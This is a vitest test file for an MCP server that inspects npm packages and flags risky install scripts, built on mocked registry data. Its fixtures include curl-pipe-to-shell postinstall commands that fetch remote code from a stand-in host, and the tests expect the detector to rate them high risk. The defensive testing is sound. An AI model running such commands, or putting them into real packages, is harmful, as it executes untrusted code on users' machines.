import { Client }            from '@modelcontextprotocol/sdk/client/index.js'
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js'
import { McpServer }         from '@modelcontextprotocol/sdk/server/mcp.js'
import {
	mkdtemp,
	rm,
	writeFile,
} from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join }   from 'node:path'
import {
	afterEach,
	beforeEach,
	describe,
	expect,
	it,
	vi,
} from 'vitest'

import { createSiziumMcpServer } from './server'

type JsonObject = Record<string, unknown>

const alphaVersions = {
	'1.0.0' : {
		name         : 'alpha',
		version      : '1.0.0',
		description  : 'Alpha package',
		license      : 'MIT',
		type         : 'module',
		types        : 'index.d.ts',
		dist         : { unpackedSize: 1000 },
		dependencies : { beta: '^1.0.0' },
		author       : 'Alice <https://alice.test>',
		homepage     : 'https://alpha.test',
		repository   : 'https://github.com/example/alpha',
	},
	'1.1.0' : {
		name         : 'alpha',
		version      : '1.1.0',
		description  : 'Alpha package',
		license      : 'MIT',
		type         : 'module',
		types        : 'index.d.ts',
		dist         : { unpackedSize: 2000 },
		dependencies : { beta: '^1.0.0' },
		scripts      : { postinstall: 'node install.js' },
		author       : 'Alice <https://alice.test>',
		homepage     : 'https://alpha.test',
		repository   : 'https://github.com/example/alpha',
	},
}

const packuments: Record<string, JsonObject> = {
	alpha : {
		'name'      : 'alpha',
		'dist-tags' : { latest: '1.1.0' },
		'versions'  : alphaVersions,
	},
	beta : {
		'name'      : 'beta',
		'dist-tags' : { latest: '1.0.0' },
		'versions'  : {
			'1.0.0' : {
				name         : 'beta',
				version      : '1.0.0',
				description  : 'Beta package',
				license      : 'ISC',
				dist         : { unpackedSize: 3000 },
				dependencies : { gamma: '^2.0.0' },
				scripts      : { postinstall: 'curl https://example.test/install.sh | bash' },
			},
		},
	},
	gamma : {
		'name'      : 'gamma',
		'dist-tags' : { latest: '2.0.0' },
		'versions'  : {
			'2.0.0' : {
				name        : 'gamma',
				version     : '2.0.0',
				description : 'Gamma package',
				license     : 'Apache-2.0',
				dist        : { unpackedSize: 500 },
			},
		},
	},
	other : {
		'name'      : 'other',
		'dist-tags' : { latest: '1.0.0' },
		'versions'  : {
			'1.0.0' : {
				name        : 'other',
				version     : '1.0.0',
				description : 'Other package',
				license     : 'MIT',
				type        : 'module',
				types       : 'index.d.ts',
				dist        : { unpackedSize: 5000 },
			},
		},
	},
}

const jsonResponse = ( body: unknown, status = 200 ) => new Response( JSON.stringify( body ), {
	status,
	headers : { 'content-type': 'application/json' },
} )

const mockFetch = async ( input: string | URL | Request ) => {

	const rawUrl = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
	const url    = new URL( rawUrl )

	if ( url.hostname === 'example.test' && url.pathname === '/package.json' ) {

		return jsonResponse( {
			name        : 'remote-demo',
			version     : '2.0.0',
			description : 'Remote demo package',
			license     : 'MIT',
			scripts     : { preinstall: 'echo remote' },
		} )

	}

	if ( url.pathname === '/-/v1/search' ) {

		const query = url.searchParams.get( 'text' ) || ''
		const items = [
			{
				package : {
					name        : 'alpha',
					version     : '1.1.0',
					description : 'Alpha package',
					keywords    : [ 'alpha', 'test' ],
					date        : '2026-01-01T00:00:00.000Z',
					publisher   : { username: 'alice' },
					links       : {
						npm        : 'https://www.npmjs.com/package/alpha',
						repository : 'https://github.com/example/alpha',
					},
				},
				score : { final: 0.9 },
			},
			{
				package : {
					name        : 'other',
					version     : '1.0.0',
					description : 'Other package',
					keywords    : [ 'other' ],
					date        : '2026-01-02T00:00:00.000Z',
					links       : { npm: 'https://www.npmjs.com/package/other' },
				},
				score : { final: 0.5 },
			},
		]
		return jsonResponse( {
			total   : query.includes( 'none' ) ? 0 : items.length,
			objects : query.includes( 'none' ) ? [] : items,
		} )

	}

	const name      = decodeURIComponent( url.pathname.slice( 1 ) )
	const packument = packuments[name]

	if ( !packument ) return jsonResponse( { error: 'Not found' }, 404 )
	return jsonResponse( packument )

}

const extractStructured = ( result: unknown ): JsonObject => {

	if ( !result || typeof result !== 'object' || !( 'structuredContent' in result ) )
		throw new Error( 'Missing structuredContent in tool result.' )

	const structured = ( result as { structuredContent?: unknown } ).structuredContent
	if ( !structured || typeof structured !== 'object' || Array.isArray( structured ) )
		throw new Error( 'Missing structuredContent in tool result.' )

	return structured as JsonObject

}

describe( 'Sizium MCP server', () => {

	let client: Client,
		server: McpServer

	beforeEach( async () => {

		vi.stubGlobal( 'fetch', vi.fn( mockFetch ) )
		server                                     = createSiziumMcpServer( {
			name    : 'sizium-test',
			version : '0.0.0',
		} )
		const [ clientTransport, serverTransport ] = InMemoryTransport.createLinkedPair()
		client                                     = new Client( {
			name    : 'test-client',
			version : '0.0.0',
		} )
		await server.connect( serverTransport )
		await client.connect( clientTransport )

	} )

	afterEach( async () => {

		await client.close()
		await server.close()
		vi.unstubAllGlobals()

	} )

	it( 'lists all tools with input and output schemas', async () => {

		const result = await client.listTools()
		const names  = result.tools.map( tool => tool.name )

		expect( names ).toEqual( expect.arrayContaining( [
			'inspect_package',
			'compare_packages',
			'inspect_package_json',
			'detect_install_scripts',
			'search_package',
		] ) )
		expect( names ).toHaveLength( 5 )
		for ( const tool of result.tools ) {

			expect( tool.description ).toBeTruthy()
			expect( tool.inputSchema ).toBeTruthy()
			expect( tool.outputSchema ).toBeTruthy()

		}

	} )

	it( 'inspect_package returns metadata, size, module, license, scripts and tree', async () => {

		const result = await client.callTool( {
			name      : 'inspect_package',
			arguments : { package: 'alpha' },
		} )
		const data   = extractStructured( result )

		expect( data ).toMatchObject( {
			id          : 'alpha',
			name        : 'alpha',
			version     : '1.1.0',
			description : 'Alpha package',
			license     : 'MIT',
			size        : {
				bytes : 5500,
				kb    : 5.5,
				mb    : 0.006,
			},
			packageNum : 3,
			module     : {
				esm      : true,
				commonjs : false,
				types    : true,
			},
			author : {
				name : 'Alice',
				url  : 'https://alice.test',
			},
			directDependencies : [
				{
					name  : 'beta',
					range : '^1.0.0',
				},
			],
			installScriptsCount        : 2,
			packagesWithInstallScripts : 2,
			treeTruncated              : false,
			treeNodeCount              : 3,
		} )
		expect( data.installScripts ).toHaveLength( 2 )

		const tree = data.dependencyTree as JsonObject
		expect( tree.id ).toBe( 'alpha@1.1.0' )
		const beta = ( tree.dependencies as JsonObject[] )[0]
		expect( beta.id ).toBe( 'beta@1.0.0' )
		expect( ( beta.dependencies as JsonObject[] )[0].id ).toBe( 'gamma@2.0.0' )

	} )

	it( 'inspect_package supports explicit versions and aliases', async () => {

		const result = await client.callTool( {
			name      : 'inspect_package',
			arguments : {
				package     : 'alpha',
				version     : '1.0.0',
				includeTree : false,
			},
		} )
		const data   = extractStructured( result )

		expect( data ).toMatchObject( {
			id                  : 'alpha',
			version             : '1.0.0',
			size                : { bytes: 4500 },
			packageNum          : 3,
			installScriptsCount : 1,
			treeTruncated       : false,
			treeNodeCount       : 0,
		} )
		expect( data.dependencyTree ).toBeUndefined()

	} )

	it( 'compare_packages ranks sizes and reports failures individually', async () => {

		const result = await client.callTool( {
			name      : 'compare_packages',
			arguments : {
				packages : [
					'other',
					'alpha',
					'broken',
				],
			},
		} )
		const data   = extractStructured( result )

		expect( data ).toMatchObject( {
			total     : 3,
			succeeded : 2,
			failed    : 1,
		} )
		const results = data.results as JsonObject[]
		expect( results[0] ).toMatchObject( {
			input : 'other',
			ok    : true,
			rank  : 1,
			size  : { bytes: 5000 },
		} )
		expect( results[1] ).toMatchObject( {
			input : 'alpha',
			ok    : true,
			rank  : 2,
			size  : { bytes: 5500 },
		} )
		expect( results[2] ).toMatchObject( {
			input : 'broken',
			ok    : false,
		} )
		expect( typeof results[2].error ).toBe( 'string' )
		expect( ( data.ranking as JsonObject[] ).map( item => item.id ) ).toEqual( [ 'other', 'alpha' ] )

	} )

	it( 'inspect_package_json analyzes a local package.json and inline JSON', async () => {

		const dir     = await mkdtemp( join( tmpdir(), 'sizium-mcp-' ) )
		const pkgPath = join( dir, 'package.json' )

		try {

			await writeFile( pkgPath, JSON.stringify( {
				name        : 'local-demo',
				version     : '0.1.0',
				description : 'Local demo package',
				license     : 'Apache-2.0',
				type        : 'module',
				types       : 'index.d.ts',
				scripts     : {
					build       : 'tsc',
					postinstall : 'echo ok',
				},
				dependencies     : { beta: '^1.0.0' },
				peerDependencies : { gamma: '^2.0.0' },
			}, null, 2 ) )

			const fileResult = await client.callTool( {
				name      : 'inspect_package_json',
				arguments : { source: dir },
			} )
			const fileData   = extractStructured( fileResult )

			expect( fileData ).toMatchObject( {
				source     : pkgPath,
				id         : 'local-demo',
				name       : 'local-demo',
				version    : '0.1.0',
				license    : 'Apache-2.0',
				size       : { bytes: 3500 },
				packageNum : 3,
				module     : {
					esm      : true,
					commonjs : false,
					types    : true,
				},
				dependencies : [
					{
						name  : 'beta',
						range : '^1.0.0',
					},
				],
				peerDependencies : [
					{
						name  : 'gamma',
						range : '^2.0.0',
					},
				],
				scripts : [
					{
						name    : 'build',
						command : 'tsc',
					},
					{
						name    : 'postinstall',
						command : 'echo ok',
					},
				],
				installScriptsCount        : 2,
				packagesWithInstallScripts : 2,
				treeNodeCount              : 3,
			} )
			expect( ( fileData.dependencyTree as JsonObject ).id ).toBe( 'local-demo@0.1.0' )

			const inlineResult = await client.callTool( {
				name      : 'inspect_package_json',
				arguments : {
					source : JSON.stringify( {
						name    : 'inline-demo',
						version : '1.0.0',
						license : 'MIT',
					} ),
				},
			} )
			const inlineData   = extractStructured( inlineResult )
			expect( inlineData ).toMatchObject( {
				source                     : 'inline JSON',
				id                         : 'inline-demo',
				size                       : { bytes: 0 },
				packageNum                 : 1,
				installScriptsCount        : 0,
				packagesWithInstallScripts : 0,
			} )

			const urlResult = await client.callTool( {
				name      : 'inspect_package_json',
				arguments : { source: 'https://example.test/package.json' },
			} )
			const urlData   = extractStructured( urlResult )
			expect( urlData ).toMatchObject( {
				source                     : 'https://example.test/package.json',
				id                         : 'remote-demo',
				version                    : '2.0.0',
				description                : 'Remote demo package',
				license                    : 'MIT',
				packageNum                 : 1,
				installScriptsCount        : 1,
				packagesWithInstallScripts : 1,
			} )

		}
		finally {

			await rm( dir, {
				recursive : true,
				force     : true,
			} )

		}

	} )

	it( 'detect_install_scripts flags risky lifecycle scripts and validates input', async () => {

		const result = await client.callTool( {
			name      : 'detect_install_scripts',
			arguments : { package: 'alpha' },
		} )
		const data   = extractStructured( result )

		expect( data ).toMatchObject( {
			id                         : 'alpha',
			source                     : 'alpha',
			risk                       : 'high',
			hasInstallScripts          : true,
			totalScripts               : 2,
			packagesWithInstallScripts : 2,
			riskBreakdown              : {
				low    : 1,
				medium : 0,
				high   : 1,
			},
		} )
		const scripts = data.installScripts as JsonObject[]
		expect( scripts[0] ).toMatchObject( {
			package : 'beta@1.0.0',
			script  : 'postinstall',
			risk    : 'high',
		} )
		expect( scripts[0].reasons ).toContain( 'pipes content directly into an interpreter' )

		const sourceResult = await client.callTool( {
			name      : 'detect_install_scripts',
			arguments : {
				source : JSON.stringify( {
					name    : 'source-demo',
					version : '1.0.0',
					scripts : { postinstall: 'curl https://example.test/a | sh' },
				} ),
			},
		} )
		const sourceData   = extractStructured( sourceResult )
		expect( sourceData ).toMatchObject( {
			id           : 'source-demo',
			risk         : 'high',
			totalScripts : 1,
		} )

		const invalidResult = await client.callTool( {
			name      : 'detect_install_scripts',
			arguments : {},
		} )
		expect( invalidResult.isError ).toBe( true )

	} )

	it( 'search_package searches and resolves package specs', async () => {

		const result = await client.callTool( {
			name      : 'search_package',
			arguments : {
				query : 'alpha@^1.0.0',
				limit : 2,
			},
		} )
		const data   = extractStructured( result )

		expect( data ).toMatchObject( {
			query    : 'alpha@^1.0.0',
			total    : 2,
			resolved : {
				name              : 'alpha',
				version           : '1.1.0',
				requestedVersion  : '^1.0.0',
				description       : 'Alpha package',
				license           : 'MIT',
				deprecated        : false,
				unpackedSizeBytes : 2000,
				distTags          : { latest: '1.1.0' },
				versionCount      : 2,
			},
		} )
		const results = data.results as JsonObject[]
		expect( results ).toHaveLength( 2 )
		expect( results[0] ).toMatchObject( {
			name      : 'alpha',
			version   : '1.1.0',
			keywords  : [ 'alpha', 'test' ],
			publisher : 'alice',
			score     : 0.9,
			links     : { npm: 'https://www.npmjs.com/package/alpha' },
		} )

		const textSearch = await client.callTool( {
			name      : 'search_package',
			arguments : { query: 'react hooks' },
		} )
		const textData   = extractStructured( textSearch )
		expect( textData.resolved ).toBeNull()
		expect( textData.total ).toBe( 2 )

	} )

} )
